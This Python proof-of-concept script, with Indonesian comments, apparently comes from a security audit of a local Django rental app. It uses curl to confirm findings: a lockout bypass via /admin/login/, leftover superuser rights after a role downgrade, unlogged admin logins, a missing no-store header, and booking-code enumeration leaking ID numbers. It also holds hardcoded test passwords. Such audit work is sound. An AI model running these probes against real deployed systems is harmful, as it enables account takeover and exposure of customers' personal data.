"""PoC tambahan — versi 3 (transport curl, cookie jar asli).

Pelajarannya: implementasi cookie jar manual di urllib (revisi 1 & 2) tidak
mempertahankan Set-Cookie dengan benar untuk endpoint ini, sehingga login
"berhasil" menurut redirect tetapi tidak membawa sesi. Versi ini memakai
`curl` sebagai transport supaya perilakunya identik dengan browser/attacker
nyata (cookie jar persisten per langkah).

Jalankan: .venv/bin/python docs/poc_tambahan.py
Target : http://127.0.0.1:8010 (instance lokal, data uji, nol perubahan kode)
"""

import json
import os
import re
import shutil
import subprocess
import sys
import tempfile

BASE = os.environ.get("TG_BASE", "http://127.0.0.1:8010")
RESULTS = []
ADMIN_PW = "Admin123!@#"
KASIR_PW = "Kasir123!@#"
BUDI_PW = "Pelanggan1!"

CURL = shutil.which("curl") or "/usr/bin/curl"


# --------------------------------------------------------------------- curl
def curl(args, jar, timeout=30):
    cmd = [CURL, "-s", "-S", "-b", jar, "-c", jar, "--max-time", str(timeout)] + args
    p = subprocess.run(cmd, capture_output=True, text=True)
    return p.stdout, p.stderr, p.returncode


def csrf_from(html):
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', html)
    return m.group(1) if m else ""


def get(jar, path):
    body, err, rc = curl(["-w", "\n__HTTP__%{http_code}", BASE + path], jar)
    idx = body.rfind("\n__HTTP__")
    if idx == -1:
        return 0, body
    code = body[idx + len("\n__HTTP__"):].strip()
    return int(code or 0), body[:idx]


def post_form(jar, path, fields, referer=None):
    html = get(jar, path)[1]
    fields = dict(fields, csrfmiddlewaretoken=csrf_from(html))
    args = ["-e", referer or BASE + path, "-w", "\n__HTTP__%{http_code} %{redirect_url}"]
    for k, v in fields.items():
        args += ["--data-urlencode", f"{k}={v}"]
    args.append(BASE + path)
    out, err, rc = curl(args, jar)
    idx = out.rfind("\n__HTTP__")
    if idx == -1:
        return 0, "", out
    tail = out[idx + len("\n__HTTP__"):].strip()
    body = out[:idx]
    parts = tail.split(" ", 1)
    return int(parts[0] or 0), (parts[1].strip() if len(parts) > 1 else ""), body


def login(jar, path, username, password):
    """Login dengan jar yang sudah ada (cookie lama dipertahankan)."""
    return post_form(jar, path, {"username": username, "password": password})


def fresh_login(jar, path, username, password):
    """Login dari jar kosong: tidak ada cookie sesi sisa yang bisa menutupi hasil."""
    if os.path.exists(jar):
        os.remove(jar)
    return login(jar, path, username, password)


def authed(jar, probe_path="/cart/"):
    """Sesi dianggap hidup bila endpoint terproteksi tidak menyajikan form login."""
    code, body = get(jar, probe_path)
    title = re.search(r"<title>(.*?)</title>", body, re.S)
    is_login_page = bool(title and "Masuk" in title.group(1))
    return code == 200 and not is_login_page


def record(code, title, severity, expected, observed, verdict, evidence=None):
    RESULTS.append(
        {
            "code": code,
            "title": title,
            "severity": severity,
            "expected_secure": expected,
            "observed": observed,
            "verdict": verdict,
            "evidence": evidence or {},
        }
    )
    print(f"[{code}] {verdict:12s} {title}")
    print(f"        expected : {expected}")
    print(f"        observed : {observed}")


# ------------------------------------------------------------------ DB helper
def django_setup():
    sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    os.environ.setdefault("DJANGO_SETTINGS_MODULE", "config.settings")
    import django

    django.setup()
    from accounts.models import SecurityEvent, User
    from rentals.models import RentalOrder

    return User, SecurityEvent, RentalOrder


def clear_rate_limit():
    import glob

    from django.conf import settings
    from django.core.cache import cache

    cache.clear()
    for p in glob.glob(os.path.join(str(settings.CACHE_DIR), "*.djcache")):
        try:
            os.remove(p)
        except OSError:
            pass


def reset_state(User):
    clear_rate_limit()
    User.objects.update(failed_login_attempts=0, locked_until=None, is_active=True)


# ----------------------------------------------------------------------- C1b
def t_c1b(workdir, User, SecurityEvent):
    reset_state(User)
    jar = os.path.join(workdir, "c1b.txt")
    before = SecurityEvent.objects.count()
    code, url, _ = login(jar, "/admin/login/", "admin", ADMIN_PW)
    code_adm, body = get(jar, "/admin/")
    ok = code_adm == 200 and "Admin situs Django" in body
    after = SecurityEvent.objects.count()
    record(
        "C1b",
        "Login sukses di /admin/login/ tidak menghasilkan SecurityEvent",
        "TINGGI",
        "setiap login (berhasil/gagal) di /admin/login/ tercatat sebagai SecurityEvent",
        f"login_ok={ok} delta_SecurityEvent={after - before}",
        "CONFIRMED" if ok and after == before else "TIDAK TERBUKTI",
        {"login_ok": ok, "events_before": before, "events_after": after},
    )


# ------------------------------------------------------------------------ C2
def t_c2(workdir, User, SecurityEvent):
    reset_state(User)
    jar = os.path.join(workdir, "c2.txt")
    # 10 percobaan gagal; counter rate-limit IP dikosongkan tiap iterasi supaya
    # yang teruji adalah ACCOUNT LOCKOUT (lapisan DB), bukan rate limit.
    for _ in range(10):
        login(jar, "/login/", "admin", "wrong-password-xyz")
        clear_rate_limit()
    admin = User.objects.get(username="admin")
    locked, counter = admin.is_locked, admin.failed_login_attempts

    # POST dengan token segar. Cookie jar TIDAK dipakai untuk authed(), karena
    # percobaan gagal di atas sudah membuat cookie `messages` di jar yang sama
    # dan itu bisa membuat probe terlihat "login" padahal bukan.
    jar_c = os.path.join(workdir, "c2_custom.txt")
    clear_rate_limit()
    code_c, url_c, html_c = fresh_login(jar_c, "/login/", "admin", ADMIN_PW)
    rejected_custom = "Akun sementara tidak dapat digunakan" in html_c
    print("        [debug] cookie jar custom:", open(jar_c).read().strip()[:300])
    # authed() akan membaca cookie sesi sisa percobaan gagal di atas -> selalu
    # pakai jar baru khusus untuk uji ini.
    jar_c_probe = os.path.join(workdir, "c2_custom_probe.txt")
    shutil.copyfile(jar_c, jar_c_probe)
    custom_authed = authed(jar_c_probe)
    # bukti eksplisit: cookie sesi tidak pernah terbentuk pada percobaan yang ditolak
    custom_has_session = "sessionid" in open(jar_c).read()
    is_login = "Masuk" in html_c[:5000]
    print(f"        [debug] custom: http={code_c} url={url_c} login_page={is_login} authed={custom_authed}")
    _c, _b = get(jar_c_probe, "/cart/")
    _t = re.search(r"<title>(.*?)</title>", _b, re.S)
    print(f"        [debug] probe /cart/: http={_c} title={_t.group(1).strip() if _t else None}")

    jar_a = os.path.join(workdir, "c2_admin.txt")
    fresh_login(jar_a, "/admin/login/", "admin", ADMIN_PW)
    code_adm, body = get(jar_a, "/admin/")
    bypass = code_adm == 200 and "Admin situs Django" in body

    record(
        "C2",
        "Account lockout dilewati total oleh /admin/login/",
        "KRITIS",
        "akun terkunci menolak SEMUA jalur autentikasi (termasuk /admin/login/)",
        f"locked={locked} counter={counter} | /login/ ditolak={rejected_custom} "
        f"sesi_kustom_hidup={custom_authed} | /admin/login/ MASUK={bypass}",
        "CONFIRMED" if locked and rejected_custom and not custom_has_session and bypass else "TIDAK TERBUKTI",
        {
            "locked": locked,
            "failed_login_attempts": counter,
            "custom_path_rejected": rejected_custom,
            "custom_session_created": custom_has_session,
            "admin_path_bypassed": bypass,
        },
    )


# ------------------------------------------------------------------------ C3
def t_c3(workdir, User, SecurityEvent):
    from accounts.roles import assign_role

    reset_state(User)
    target = User.objects.get(username="siti")
    assign_role(target, "Admin", exclusive=True)
    User.objects.filter(pk=target.pk).update(is_staff=True, is_superuser=True)
    target.refresh_from_db()
    before = {
        "is_staff": target.is_staff,
        "is_superuser": target.is_superuser,
        "groups": sorted(target.groups.values_list("name", flat=True)),
    }

    jar = os.path.join(workdir, "c3_admin.txt")
    login(jar, "/login/", "admin", ADMIN_PW)
    code, _ = get(jar, f"/dashboard/admin/users/{target.pk}/manage/")
    post_form(
        jar,
        f"/dashboard/admin/users/{target.pk}/manage/",
        {
            "action": "profile_role",
            "role": "Customer",
            "first_name": target.first_name or "",
            "last_name": target.last_name or "",
            "email": target.email,
            "phone_number": target.phone_number or "",
            "address": target.address or "",
            "is_active": "1",
        },
    )
    target.refresh_from_db()
    after = {
        "is_staff": target.is_staff,
        "is_superuser": target.is_superuser,
        "groups": sorted(target.groups.values_list("name", flat=True)),
    }

    # Apakah sisa privilege benar-benar bisa dipakai?
    jar_s = os.path.join(workdir, "c3_siti.txt")
    login(jar_s, "/admin/login/", "siti", BUDI_PW)
    code_adm, body = get(jar_s, "/admin/")
    admin_access = code_adm == 200 and "Admin situs Django" in body
    code_pii, pii = get(jar_s, "/admin/rentals/rentalorder/")
    pii_ok = code_pii == 200 and "TG-" in pii

    record(
        "C3",
        "Downgrade role Admin -> Customer menyisakan is_staff / is_superuser",
        "KRITIS",
        "setelah downgrade: groups={Customer}, is_staff=False, is_superuser=False, /admin/ ditolak",
        f"sebelum={before} | sesudah={after} | akses /admin/={admin_access} | "
        f"daftar pesanan PII={pii_ok}",
        "CONFIRMED"
        if after["groups"] == ["Customer"] and (after["is_staff"] or after["is_superuser"]) and admin_access
        else "TIDAK TERBUKTI",
        {"before": before, "after": after, "admin_access": admin_access, "pii_list": pii_ok},
    )

    # bersihkan
    User.objects.filter(pk=target.pk).update(is_staff=False, is_superuser=False)
    assign_role(target, "Customer", exclusive=True)


# ------------------------------------------------------------------------ H5
def t_h5(workdir, User, SecurityEvent, RentalOrder):
    reset_state(User)
    order = RentalOrder.objects.filter(user__username="budi").order_by("-created_at").first()
    if order is None:
        record("H5", "Bukti bayar", "TINGGI", "-", "tidak ada order budi", "SKIP")
        return
    RentalOrder.objects.filter(pk=order.pk).update(
        status="MENUNGGU_PEMBAYARAN", payment_method="TRANSFER_BCA"
    )
    order.refresh_from_db()

    png1 = os.path.join(workdir, "p1.png")
    png2 = os.path.join(workdir, "p2.png")
    with open(png1, "wb") as f:
        f.write(bytes.fromhex("89504e470d0a1a0a0000000d49484452") + b"P1" * 40)
    with open(png2, "wb") as f:
        f.write(bytes.fromhex("89504e470d0a1a0a0000000d49484452") + b"P2" * 40)

    jar = os.path.join(workdir, "h5.txt")
    login(jar, "/login/", "budi", BUDI_PW)
    detail = f"/orders/{order.order_code}/"
    html = get(jar, detail)[1]
    tok = csrf_from(html)
    up = detail + "upload-proof/"

    def upload(path):
        out, err, rc = curl(
            [
                "-e",
                BASE + detail,
                "-F",
                f"csrfmiddlewaretoken={tok}",
                "-F",
                "payment_method=TRANSFER_BCA",
                "-F",
                f"payment_proof=@{path};type=image/png",
                "-w",
                "\n%{http_code}",
                BASE + up,
            ],
            jar,
        )
        return int(out.rpartition("\n")[2] or 0)

    code1 = upload(png1)
    order.refresh_from_db()
    first_name = order.payment_proof.name
    first_path = os.path.join(str(__import__("django.conf", fromlist=["settings"]).settings.MEDIA_ROOT), first_name)

    # unggah ulang: token boleh sama, nama UUID selalu baru
    code2 = upload(png2)
    order.refresh_from_db()
    second_name = order.payment_proof.name
    old_exists = bool(first_name) and os.path.isfile(first_path)

    headers, _, _ = curl(["-D", "-", "-o", "/dev/null", BASE + detail + "proof/"], jar)
    cache_control = re.search(r"(?i)^cache-control:\s*(.+)$", headers, re.M)
    cache_control = cache_control.group(1).strip() if cache_control else "<tidak ada>"

    from django.conf import settings

    on_disk = 0
    for root, _, files in os.walk(str(settings.MEDIA_ROOT)):
        on_disk += len([f for f in files if f.lower().endswith((".png", ".jpg", ".jpeg", ".webp", ".pdf"))])
    referenced = (
        RentalOrder.objects.exclude(payment_proof="").exclude(payment_proof__isnull=True).count()
    )

    ok = code1 == 302 and code2 == 302 and bool(second_name) and second_name != first_name
    record(
        "H5",
        "Endpoint bukti bayar tanpa Cache-Control: no-store (berkas sensitif bisa disimpan browser/proxy)",
        "TINGGI",
        "Cache-Control memuat no-store/private untuk berkas bukti bayar",
        f"upload={code1}/{code2} | {first_name} -> {second_name} | "
        f"berkas_lama_masih_ada={old_exists} | Cache-Control='{cache_control}' | "
        f"berkas_di_disk={on_disk} dirujuk_DB={referenced}",
        "CONFIRMED" if ok and "no-store" not in cache_control.lower() else "TIDAK TERBUKTI",
        {
            "upload_codes": [code1, code2],
            "first_name": first_name,
            "second_name": second_name,
            "old_file_still_on_disk": old_exists,
            "cache_control": cache_control,
            "files_on_disk": on_disk,
            "referenced_in_db": referenced,
        },
    )
    RentalOrder.objects.filter(pk=order.pk).update(status="MENUNGGU_PEMBAYARAN")


# ------------------------------------------------------------------------ M7
def t_m7(workdir, User, SecurityEvent):
    reset_state(User)
    jar = os.path.join(workdir, "m7.txt")
    login(jar, "/login/", "kasir", KASIR_PW)
    probes = []
    for q in ["TG-", "TG-2", "TG-20", "TG-2026"]:
        body, _, _ = curl(
            [
                "-H",
                "X-Requested-With: XMLHttpRequest",
                "-H",
                "Accept: application/json",
                BASE + f"/dashboard/orders/lookup/?q={q}&format=json",
            ],
            jar,
        )
        try:
            data = json.loads(body)
        except json.JSONDecodeError:
            data = {}
        probes.append(
            {
                "q": q,
                "ok": bool(data.get("ok")),
                "order_code": data.get("order_code"),
                "nik": data.get("id_card_number"),
                "phone": data.get("phone_number"),
            }
        )
        print(f"        q={q!r} -> ok={data.get('ok')} code={data.get('order_code')} nik={data.get('id_card_number')}")

    leaked = [p for p in probes if p["ok"] and p["nik"]]
    record(
        "M7",
        "Enumerasi kode booking via fallback icontains + NIK/telepon penuh di JSON",
        "SEDANG",
        "lookup hanya menerima kode utuh/NIK 16 digit; NIK dimasking",
        f"{len(leaked)}/{len(probes)} tebakan parsial ('TG-') mengembalikan kode order + NIK 16 digit",
        "CONFIRMED" if leaked else "TIDAK TERBUKTI",
        {"probes": probes},
    )


# ------------------------------------------------------------------------ H2
def t_h2():
    import inspect

    from rentals import services

    src = inspect.getsource(services._deduct_stock)
    per_item = "for item in order.items" in src and "totals" not in src
    record(
        "H2",
        "Pemeriksaan stok saat konfirmasi per-item, bukan agregat per produk",
        "TINGGI",
        "satu sumber kebenaran: agregasi per product_id (seperti cart_is_valid)",
        f"_deduct_stock memakai loop per item tanpa agregasi={per_item}",
        "CONFIRMED" if per_item else "TIDAK TERBUKTI",
        {"snippet": src.strip()[:300]},
    )


def main():
    User, SecurityEvent, RentalOrder = django_setup()
    workdir = tempfile.mkdtemp(prefix="tg_poc_")
    print(f"target = {BASE}\nworkdir = {workdir}\n")
    t_c1b(workdir, User, SecurityEvent)
    t_c2(workdir, User, SecurityEvent)
    t_c3(workdir, User, SecurityEvent)
    t_h5(workdir, User, SecurityEvent, RentalOrder)
    t_m7(workdir, User, SecurityEvent)
    t_h2()

    print("\n=== RINGKASAN ===")
    for r in RESULTS:
        print(f"{r['code']:4s} {r['severity']:8s} {r['verdict']:12s} {r['title']}")
    confirmed = [r for r in RESULTS if r["verdict"] == "CONFIRMED"]
    print(f"\nCONFIRMED {len(confirmed)}/{len(RESULTS)}")
    with open("/tmp/tg_poc_tambahan.json", "w") as f:
        json.dump(RESULTS, f, indent=2, default=str)
    print("hasil mesin: /tmp/tg_poc_tambahan.json")


if __name__ == "__main__":
    main()
